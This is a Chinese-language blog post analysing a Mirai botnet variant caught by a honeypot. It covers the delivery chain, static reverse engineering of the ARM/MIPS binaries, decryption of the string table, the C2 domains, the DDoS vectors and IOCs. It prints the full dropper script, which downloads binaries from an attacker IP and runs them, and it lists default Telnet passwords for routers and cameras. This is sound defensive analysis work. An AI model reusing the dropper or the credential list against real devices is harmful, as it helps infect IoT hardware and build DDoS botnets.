---
title: "用 Honetix 拿个 521 字节小样本小试牛刀：顺藤摸瓜拆解一个 Mirai 变种"
date: 2026-12-22T11:20:00-03:30
draft: false

translationKey: honetix-mirai-sample-triage
slug: honetix-mirai-sample-triage

tags: ["Honetix", "Honeypot", "Cowrie", "Mirai", "Malware Analysis", "Reverse Engineering", "Security", "IoT"]
categories: ["engineering"]

summary: "Honetix 搭好后的第一次样本分析练习：从一个 521 字节的 wget.sh dropper 出发，还原完整的 Cowrie Telnet 投递链，并在隔离 VM 中纯静态拆解二阶段 arm7 ELF、破解其自定义字符串加密，整理出背后归属线索、C2 基础设施、7 种 DDoS 攻击向量与实际危害。"
---

## 写在前面

上一篇聊完怎么搭 Honetix，这篇文章拿它来小试牛刀——从样本库里挑一个看起来最不起眼的 **521 字节小脚本**，完整走一遍“选样本 → 看会话上下文 → 找齐二阶段载荷 → 隔离环境纯静态分析 → 提炼 IOC 与结论”的流程。

原本以为是个随手看看就能翻篇的小脚本，结果顺藤摸瓜把整条多阶段投递链和四个架构的二阶段 ELF 全拎出来了，拆开之后还是一个带着自定义字符串加密、2026 年末仍在活跃的 **Mirai 变种**。全程纯静态分析，没有在任何环境里执行样本。

## 第一步：从 `wget.sh` 还原完整投递现场

挑中的起点样本是 Cowrie 抓到的 `wget.sh`（SHA-256：`5719bf7113fb6d32a1d54a8b2acb325775e1b775acd7d122a4022bd71ce61394`，521 字节）。因为只有几百字节，在 Honetix 的样本库里可以直接文本预览，内容非常直白：

```sh
#!/bin/sh

rm -rf XKJDSA
rm -rf PRTQWE
rm -rf AFGHTY
rm -rf NVBXUE
rm -rf WLOPKJ
rm -rf DFGJHS
rm -rf SDVXCV

cp /bin/busybox busybox

/bin/busybox wget http://103.153.68.126/arm5    -O- > PRTQWE; chmod 777 PRTQWE; ./PRTQWE telnet
/bin/busybox wget http://103.153.68.126/arm7    -O- > AFGHTY; chmod 777 AFGHTY; ./AFGHTY telnet
/bin/busybox wget http://103.153.68.126/mips    -O- > NVBXUE; chmod 777 NVBXUE; ./NVBXUE telnet
/bin/busybox wget http://103.153.68.126/mipsel    -O- > WLOPKJ; chmod 777 WLOPKJ; ./WLOPKJ telnet
```

如果只看这几行脚本，信息量有限；但结合 Honetix 关联的 Cowrie Telnet 会话（端口 `23` / 容器内 `2223`，弱口令 `admin/P@ssw0rd` 登录），就能把攻击者的整套开场动作拼出来：

1. **先杀同行清场**：登录成功后先遍历 `/proc/[0-9]*/maps`，粗暴 `kill -9` 掉没有映射 `/lib/`、`/lib64/` 或 `.so` 的静态链接进程，再读取 `/proc/mounts` 清理可疑挂起进程。这是非常典型的 IoT 僵尸网络“抢地盘”手法。
2. **遍历寻找可写可执行目录**：依次在 `/tmp`、`/var`、`/var/tmp`、`/var/run`、`/dev`、`/dev/shm`、`/etc`、`/mnt`、`/usr`、`/boot`、`/home`、`/root` 下创建并尝试执行空文件 `0`。
3. **多协议并发拉取 Dropper**：同时尝试 `busybox wget`（`wget.sh`）、`busybox tftp`（`tftp.sh`）、`busybox ftpget`（`ftpget.sh`）和 `curl`（`curl.sh`）。
4. **盲下四架构二进制**：不做 `uname -m` 探测，直接把 `arm5`、`arm7`、`mips`、`mipsel` 四个 ELF 依次落地为随机大写文件名、赋予 `777` 权限并带参数 `telnet`（通常是感染渠道标签）依次尝试执行，哪个匹配当前 CPU 就跑哪个。
5. **内联 ELF 兜底**：如果下载工具全部失败，脚本还会直接用 `/bin/busybox echo -ne "\x7f\x45\x4c\x46..." >> .d` 分段硬写一个微型 ARM32 ELF 到目标机上执行。

## 第二步：收齐二阶段 ELF，进隔离环境静态拆解

顺着这条会话日志，Honetix 的去重样本库里其实已经把同一条链抓到的二阶段文件几乎全收齐了：

| 文件名 | 大小 | SHA-256（前 16 位） | 说明 |
| :--- | ---: | :--- | :--- |
| `wget.sh` | 521 B | `5719bf7113fb6d32` | HTTP wget 投递脚本 |
| `ftpget.sh` | 470 B | `dec90188c022f8be` | FTP ftpget 投递脚本（直接以架构名落盘） |
| `curl.sh` | 432 B | `f533f666179c215d` | HTTP curl 投递脚本（落地为另一组随机大写名） |
| `arm5` | 83,368 B | `b77903876f2576f1` | ARM32 LSB 静态链接 stripped ELF |
| `arm7` | 108,016 B | `dea6ea54f93fc253` | ARM32 EABI4 LSB 静态链接 stripped ELF |
| `mips` | 115,788 B | `5ab565ab4e4eae7a` | MIPS 大端静态链接 stripped ELF |
| `mipsel` | 117,868 B | `4ffd7c1b8f504133` | MIPS 小端静态链接 stripped ELF |

把这些文件通过管道只读转存进一台隔离的 Ubuntu 24.04 分析虚拟机（`chmod 0400`，不赋予执行权限，不落宿主机盘）后，先做基础分诊：

- **均未加壳**：四个 ELF 体积在 83–118 KB 之间，信息熵在 `5.46–6.03`，没有 UPX 特征，节表是标准静态链接结构（`.init` / `.text` / `.fini` / `.rodata` / `.data` / `.bss`）。
- **同源编译**：四个架构共享完全一致的加密 C2 密文、标记串与明文特征，说明来自同一份源码的交叉编译产物。
- **只有 ARM / MIPS**：这套投递包没有附带 `x86` / `x86_64` 二进制，瞄准的对象非常明确就是嵌入式和 IoT 硬件，而不是常规云主机或 PC。

下面以结构最规整的 `arm7` 为主样本展开拆解。

## 第三步：明文特征与自定义字符串加密破解

### `.rodata` 里的明文线索

先翻了一遍 `arm7` 的 `.rodata` 和 `.data`，已经能直接看到大量行为轮廓：

- **自扩散指令模板**：包含完整的 `/bin/busybox wget http://.../wget.sh -O- | sh`、`/bin/busybox tftp`、`ftpget`、`curl` 以及 `GET /dlr.`、`User-Agent: Wget`、`/bin/busybox echo -ne`、`iptables -F`——和蜜罐日志里看到的攻击命令严丝合缝。
- **庞大的 Telnet 弱口令字典**（`0x20578..0x20c90`）：除了经典的 Mirai 默认口令外，还混入了大量针对路由器、IPCam、光猫和 OLT 设备的凭据，例如 `Zte521`、`Pon521`、`Zxic521`、`Xpon@Olt9417#`、`7ujMko0vizxv`、`hkipc2016`、`e8ehomeasb`、`telecomadmin`、`fiberhome`、`huawei`、`VnT3ch@dm1n`、`dnsekakf2$$`、`P@ssw0rd` 等。
- **5 个硬编码 DNS 解析器**（`0x203c0`）：依次是 `114.114.114.114`、`223.5.5.5`（阿里）、`119.29.29.29`（腾讯）、`8.8.8.8`（Google）和 `1.1.1.1`（Cloudflare）。
- **一段明文梗字符串**（`0x20378`）：`MomGetTheCamera!`。

### 破解自定义加密字符串表

常规老版 Mirai 喜欢用单字节 `0x22` XOR 隐藏字符串，但这个样本里扫遍 255 个单字节密钥都没命中。顺着 `.text` 里的 `table_init` 引用表往下看，发现它把加密串放在 `.rodata` 的 `0x21048..0x215e8`（共 29 个 1-indexed 表项），并换成了一套更复杂的自定义混淆：

- 在 `0x215e8` 存放 4 个 32 位密钥字：`0xdeadbeef`、`0xcafebabe`、`0xe0a4cbd6`、`0xbadc0de5`；
- 初始化阶段使用 ANSI C LCG（`state = state * 0x41c64e6d + 0x3039`）配合自定义多轮 RC4 类 S-box KSA 生成状态表；
- 解密阶段（`table_retrieve_val`）在 PRGA 过程中叠加 LFSR（多项式 `0x00d800a4`）和位旋转输出异或密钥流，并按字节位置作用于每个表项。

好在所有表项共享同一条按位置对齐的密钥流。观察到多个表项开头字节完全相同，结合已知明文（`0x215c8` = `/proc/net/route`、`0x2132c` = 小写优先的 64 位 Base64 字符表）做已知明文推导，直接恢复出前 64 字节密钥流，把核心配置全解出来了：

| 表项 ID | 地址 | 解密内容 | 对应代码用途 |
| ---: | :--- | :--- | :--- |
| `1` | `0x21048` | **`yummycandybar.st`** | 主 C2 域名（`0x0cc48` 处与 `table#4` 一起解锁建立 TCP 连接） |
| `2` | `0x2105c` | **`rudolphrescueshop.st`** | 扫描/战果上报域名（`0x0f24c` 处与 `table#5` 一起解锁） |
| `3` | `0x21074` | **`stun.l.google.com`** | STUN 公网 IP 探测（端口固定 `19302`，硬编码回退 IP `74.125.250.129`） |
| `4` | `0x21088` | `5060\|4569\|16384\|16385\|...` | 主 C2 端口列表（VoIP/RTP 常用端口段，规避常规检测） |
| `5` | `0x21104` | `17453\|22891\|31677\|44902\|...` | 上报/辅助服务高位端口列表 |
| `6` | `0x21160` | **`all u mfkers viva mexicooo`** | 内置标记/挑衅字符串 |
| — | `0x2117c` | `init\|systemd\|udevd\|rtspSer...` | 查杀白名单进程关键字 |
| — | `0x21234` | `wget\|curl\|tftp\|mount\|ftpge...` | 查杀目标进程关键字（针对下载器与竞品） |
| — | `0x2139c` | `qemu\|qemu-system\|qemu-kvm\|...` | 反虚拟机/沙箱检测关键字 |
| — | `0x21464` | `/usr/bin/\|/usr/sbin/\|/syst...` | 受保护的系统目录前缀 |
| — | `0x212a4` / `0x212d4` / `0x212d8` | `/proc/self/oom_...`、`-17`、`-1000` | 调整 OOM 评分避免被内核优先杀掉 |
| — | `0x21290` / `0x2138c` / `0x215c8` / `0x215d8` | `/proc/mounts`、`/proc/net/tcp`、`/proc/net/route`、`/sys/class/net/` | 网卡、路由、连接与环境探测 |

## 第四步：拆解能力——7 种 DDoS 向量与对抗逻辑

在 `.data` 的 `0x2a0e0` 处有一张清晰的攻击分发表，一共注册了 **7 个攻击函数指针（ID `0`–`6`）**。逐个检查它们的 `socket()` 参数和引用常量，行为非常明确：

| ID | 入口地址 | `socket()` 调用 | 静态识别类型 |
| ---: | :--- | :--- | :--- |
| `0` | `0x0a3a8` | `AF_INET, SOCK_DGRAM, UDP` | UDP 洪泛（变体 1） |
| `1` | `0x0a0dc` | `AF_INET, SOCK_DGRAM, UDP` | UDP 洪泛（变体 2） |
| `2` | `0x09d98` | `AF_INET, SOCK_DGRAM, UDP` | UDP 洪泛（变体 3） |
| `3` | `0x09680` | `AF_INET, SOCK_RAW, TCP` | **TCP SYN 洪泛**（唯一引用 `0x2a0b8` 伪造 SYN TCP 选项字节：MSS / WScale / SACK / Timestamp） |
| `4` | `0x087f0` | `AF_INET, SOCK_RAW, TCP` | **TCP ACK 洪泛**（纯 Raw TCP 构包） |
| `5` | `0x08e70` | `SOCK_STREAM` + `SOCK_RAW (TCP)` | **TCP STOMP 洪泛**（先正常完成 TCP 握手获取序列号，再用 Raw Socket 灌包绕过部分状态防火墙） |
| `6` | `0x08290` | `AF_INET, SOCK_RAW, GRE (47)` | **GRE 隧道洪泛** |

除此之外，代码在 `0x0c054` 还直接打开了 `socket(AF_NETLINK, SOCK_DGRAM, NETLINK_INET_DIAG)`，用来直接向内核查询当前套接字与端口占用情况，配合 `/proc/net/tcp` 和进程 Killer 机制精准清理竞争对手。

## 最终结论：这程序是谁弄的？会造成什么影响？

### 1. 关于归属：它是什么背景、谁在运营？

先说边界：**单靠样本本身无法实名溯源到某个具体的自然人或组织**，但技术证据和公开情报已经能勾勒出非常清晰的画像：

- **代码谱系**：它属于 **2026 年末活跃的 Mirai 变种**。公开威胁情报（如 Abuse.ch ThreatFox）已将 `yummycandybar.st` 和 `rudolphrescueshop.st` 标记为 Mirai（关联 **Katana** 等同源分支）的 C2 与扫描上报基础设施，内部同时携带 `all u mfkers viva mexicooo` 和 `MomGetTheCamera!` 两个辨识度极高的字符串。
- **操作特征与目标地域**：它虽然内置了带有西语口号的标记串（更可能是源码分支作者或二次改包者的签名/玩笑），但技术配置上明显针对了**包含中国大陆及亚太区在内的广泛 IoT 网络环境**——5 个硬编码 DNS 里前 3 个直接用了国内公共 DNS（`114.114.114.114`、`223.5.5.5`、`119.29.29.29`），弱口令字典里也塞满了常见国产与运营商定制的路由器、光猫、摄像头及 OLT 默认凭据（中兴 `Zte521`/`Zxic521`、烽火 `fiberhome`、华为 `huawei`、电信 `e8ehomeasb`/`telecomadmin` 等）。
- **投递节点性质**：这次捕获到的爆破与投递服务器 `103.153.68.126` 归属越南 `AS131366`。在僵尸网络生态里，这类 HTTP/FTP 投递机通常是被提前拿下的跳板或廉价租用 VPS，本身并不能直接等同于幕后运营者的真实所在地。
- **工程取向**：在 Mirai 圈子里，源码泄漏和分支二改非常普遍。结合自定义 LCG+RC4+LFSR 字符串表、VoIP/高位端口混淆、反 QEMU 检测以及国内 DNS/弱口令补强来看，这是一个**在公开 Mirai 分支上做过明确实用化改造、正在持续维护和扩池的 DDoS 僵尸网络变种**。

### 2. 它会造成什么影响？

这个程序**不窃取个人文件、不挖矿、也不做勒索加密**，它的商业与破坏逻辑非常单一：**攒尽可能多的廉价联网设备 → 对外输出可控的大规模 DDoS 流量**。一旦它在脆弱的 ARM/MIPS 设备上真正运行起来，影响分为三个层面：

- **对被感染的 IoT 设备本身**：先用 `iptables -F` 清空防火墙规则，再暴力查杀其他下载器和无动态库映射的静态进程（在复杂设备上可能误杀原有服务或运维进程）；随后通过修改 OOM 权重赖在内存里，持续占用 CPU 和上行带宽做全网扫描与发包，直接导致路由器、摄像头或光猫发热、卡顿、断流甚至失控。
- **对外部受害目标**：积攒成规模后，受控节点会监听 `yummycandybar.st` 下发的指令，随时以 7 种 L3/L4 洪泛方式并发冲击目标 IP 或服务。尤其是自带合法握手铺垫的 **TCP STOMP** 和 **GRE/UDP 洪泛**，对中小型网站、游戏服务器、API 接口乃至普通接入层带宽都足以造成明显的拒服影响。
- **对整个互联网生态的持续扩散**：作为内置 Telnet 蠕虫的样本，每台沦陷设备都会变成新的扫描源和感染源，不断用内置弱口令字典撞击其他暴露在公网的路由器、光猫、监控头和 OLT，把命中的新目标持续上报给 `rudolphrescueshop.st`，形成滚动放大的肉鸡池。

## IOC 汇总

| 类型 | 指标 | 说明 |
| :--- | :--- | :--- |
| IPv4 | `103.153.68.126` | 爆破源与多协议投递服务器（越南 AS131366） |
| 域名 | `yummycandybar.st` | 主 C2 域名 |
| 域名 | `rudolphrescueshop.st` | 扫描结果上报 / 辅助基础设施域名 |
| SHA-256 | `5719bf7113fb6d32a1d54a8b2acb325775e1b775acd7d122a4022bd71ce61394` | `wget.sh`（521 B） |
| SHA-256 | `dec90188c022f8be762d1019613d9c1bf25beba5583e8ad1699aad59f763add2` | `ftpget.sh`（470 B） |
| SHA-256 | `f533f666179c215da97d8154ecb73df394eccc2a8edbb21b6f14d31b4fc75d77` | `curl.sh`（432 B） |
| SHA-256 | `b77903876f2576f16e26ea5c4f3d0fc25df203993022688d9b1e37ac55a99df5` | `arm5` ELF（83,368 B） |
| SHA-256 | `dea6ea54f93fc253cf4eae6c18e9b212a1884bfc905ac48e1b1b8d2db11dfefa` | `arm7` ELF（108,016 B） |
| SHA-256 | `5ab565ab4e4eae7a899a764ad2f7d696d099573a8a3f2ca344b1068dd3cae19d` | `mips` ELF（115,788 B） |
| SHA-256 | `4ffd7c1b8f50413394af8bf7a11ea09ce60f57d797253ce738803183bcb27ed2` | `mipsel` ELF（117,868 B） |

## 写在最后

作为 Honetix 搭好后的第一次练手，这个样本比预期有意思不少：一个 521 字节的 `wget.sh` 本身几乎没有秘密，但借助蜜罐平台关联的会话上下文和去重样本库，顺手就把整条投递链、四架构载荷、自定义加密表、C2/上报域名和攻击向量全都串起来了。

下一步打算从 H0neytr4p 捕获的 Web 漏洞载荷里再挑一个风格完全不同的样本，看看和这种经典的 IoT Telnet 蠕虫有什么差别。
